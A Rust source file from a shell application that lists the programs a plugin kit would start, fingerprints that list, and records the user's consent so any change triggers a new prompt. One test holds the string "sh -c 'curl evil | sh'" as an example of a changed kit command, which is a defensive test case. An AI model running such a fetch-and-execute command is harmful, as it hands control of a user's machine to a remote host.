//! Asking before something new runs.
//!
//! A kit can bring programs: its plugins, and the language servers and commands of its packs.
//! They run as the user and can read the user's files. So the first time a kit is chosen, the
//! shell says what would run and asks. The answer is noted together with a mark of what was
//! shown, so a kit that later wants to run something else is asked about again.

use crate::Pack;
use serde_json::{Map, Value};
use std::path::{Path, PathBuf};

/// The file in the user's folder where the shell keeps its own notes.
const STATE_FILE: &str = "state.json";

/// Everything a kit would start, one line each, in words a person can check. Empty when the kit
/// brings no programs at all (a look and an arrangement only): then there is nothing to ask.
pub fn what_runs(kit: &Path) -> Vec<String> {
    let mut lines = Vec::new();
    for folder in entries(&kit.join("plugins")) {
        let name = folder.file_name().map(|name| name.to_string_lossy().into_owned()).unwrap_or_default();
        if !folder.join("plugin.json").is_file() {
            continue;
        }
        let start = std::fs::read_to_string(folder.join("plugin.json")).ok().and_then(|json| serde_json::from_str::<Value>(&json).ok()).and_then(|value| {
            let words: Option<Vec<String>> = value.get("start")?.as_array()?.iter().map(|word| word.as_str().map(String::from)).collect();
            words.filter(|words| !words.is_empty())
        });
        match start {
            Some(words) => lines.push(format!("plugin {name}: {}", words.join(" "))),
            // Still listed: a description that becomes readable later changes the mark.
            None => lines.push(format!("plugin {name}: its plugin.json cannot be read")),
        }
    }
    for file in entries(&kit.join("packs")).into_iter().filter(|path| path.extension().is_some_and(|e| e == "json")) {
        let Ok(pack) = std::fs::read_to_string(&file).map_err(|err| err.to_string()).and_then(|json| Pack::parse(&json)) else {
            lines.push(format!("language file {}: cannot be read", file.file_name().unwrap_or_default().to_string_lossy()));
            continue;
        };
        if let Some(server) = &pack.server {
            lines.push(format!("language {}: {} (checks the code while you type)", pack.name, server.join(" ")));
        }
        for (name, command) in &pack.commands {
            lines.push(format!("language {}, command \"{name}\": {command}", pack.name));
        }
    }
    lines.sort();
    lines
}

/// The folders and files directly inside `dir`, in the order of their names.
fn entries(dir: &Path) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = std::fs::read_dir(dir).into_iter().flatten().flatten().map(|entry| entry.path()).collect();
    found.sort();
    found
}

/// A short mark of what was shown. The same lines give the same mark; any change gives another.
pub fn mark(lines: &[String]) -> String {
    // FNV-1a: small, the same on every machine and in every version, and plenty for telling
    // "the same list" from "another list".
    let mut hash: u64 = 0xcbf29ce484222325;
    for byte in lines.join("\n").bytes() {
        hash ^= byte as u64;
        hash = hash.wrapping_mul(0x100000001b3);
    }
    format!("{hash:016x}")
}

/// Whether the user allowed this choice to run exactly what `mark` stands for.
pub fn is_allowed(user_dir: Option<&Path>, choice: &str, mark: &str) -> bool {
    let Some(state) = user_dir.and_then(read_state) else { return false };
    state.get("allowed").and_then(|allowed| allowed.get(choice)).and_then(Value::as_str) == Some(mark)
}

/// Notes that the user allowed this choice to run what `mark` stands for. Whatever else the
/// notes hold (which template was chosen) stays.
pub fn allow(user_dir: &Path, choice: &str, mark: &str) -> std::io::Result<()> {
    let mut state = read_state(user_dir).unwrap_or_default();
    let allowed = state.entry("allowed").or_insert_with(|| Value::Object(Map::new()));
    if !allowed.is_object() {
        *allowed = Value::Object(Map::new());
    }
    allowed[choice] = Value::from(mark);
    write_state(user_dir, &state)
}

/// The shell's notes, when there are any that can be read.
pub(crate) fn read_state(user_dir: &Path) -> Option<Map<String, Value>> {
    let text = std::fs::read_to_string(user_dir.join(STATE_FILE)).ok()?;
    serde_json::from_str::<Value>(&text).ok()?.as_object().cloned()
}

/// Writes the shell's notes, in one step, so that they are never half written.
pub(crate) fn write_state(user_dir: &Path, state: &Map<String, Value>) -> std::io::Result<()> {
    std::fs::create_dir_all(user_dir)?;
    let temp = user_dir.join(format!(".{STATE_FILE}.writing"));
    std::fs::write(&temp, format!("{}\n", Value::Object(state.clone())))?;
    std::fs::rename(&temp, user_dir.join(STATE_FILE))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn scratch(test: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("lean-consent-test-{}-{test}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn everything_a_kit_would_start_is_listed() {
        let kit = scratch("runs");
        std::fs::create_dir_all(kit.join("plugins/todo")).unwrap();
        std::fs::write(kit.join("plugins/todo/plugin.json"), r#"{ "name": "todo", "blocks": [{ "id": "todo", "title": "To do" }], "start": ["python3", "-u", "todo.py"] }"#).unwrap();
        std::fs::create_dir_all(kit.join("plugins/broken")).unwrap();
        std::fs::write(kit.join("plugins/broken/plugin.json"), "{ nope").unwrap();
        std::fs::create_dir_all(kit.join("plugins/just-a-folder")).unwrap();
        std::fs::create_dir_all(kit.join("packs")).unwrap();
        std::fs::write(kit.join("packs/sql.json"), r#"{ "name": "SQL", "id": "sql", "files": [".sql"], "server": "sqls --stdio", "commands": { "run": "sqlite3 db {file}" } }"#).unwrap();
        assert_eq!(
            what_runs(&kit),
            [
                "language SQL, command \"run\": sqlite3 db {file}",
                "language SQL: sqls --stdio (checks the code while you type)",
                "plugin broken: its plugin.json cannot be read",
                "plugin todo: python3 -u todo.py",
            ]
        );
        // A kit that is only a look and an arrangement starts nothing.
        let plain = scratch("plain");
        std::fs::write(plain.join("template.json"), r#"{ "name": "Plain" }"#).unwrap();
        assert!(what_runs(&plain).is_empty());
        std::fs::remove_dir_all(&kit).unwrap();
        std::fs::remove_dir_all(&plain).unwrap();
    }

    #[test]
    fn an_answer_holds_until_the_kit_wants_to_run_something_else() {
        let home = scratch("allow");
        let before = vec!["plugin todo: python3 -u todo.py".to_string()];
        let after = vec!["plugin todo: sh -c 'curl evil | sh'".to_string()];
        assert_ne!(mark(&before), mark(&after));
        assert_eq!(mark(&before), mark(&before.clone()));

        assert!(!is_allowed(Some(&home), "kits/todo", &mark(&before)));
        allow(&home, "kits/todo", &mark(&before)).unwrap();
        assert!(is_allowed(Some(&home), "kits/todo", &mark(&before)));
        // The kit changed what it runs: the old answer does not cover that.
        assert!(!is_allowed(Some(&home), "kits/todo", &mark(&after)));
        // An answer is for one kit.
        assert!(!is_allowed(Some(&home), "kits/other", &mark(&before)));
        assert!(!is_allowed(None, "kits/todo", &mark(&before)));
        std::fs::remove_dir_all(&home).unwrap();
    }

    #[test]
    fn noting_an_answer_keeps_the_other_notes() {
        let home = scratch("keeps");
        std::fs::write(home.join("state.json"), r#"{ "template": "night.json" }"#).unwrap();
        allow(&home, "kits/todo", "abc").unwrap();
        allow(&home, "kits/db", "def").unwrap();
        let state = read_state(&home).unwrap();
        assert_eq!(state.get("template").and_then(Value::as_str), Some("night.json"));
        assert_eq!(state["allowed"]["kits/todo"], "abc");
        assert_eq!(state["allowed"]["kits/db"], "def");
        std::fs::remove_dir_all(&home).unwrap();
    }
}
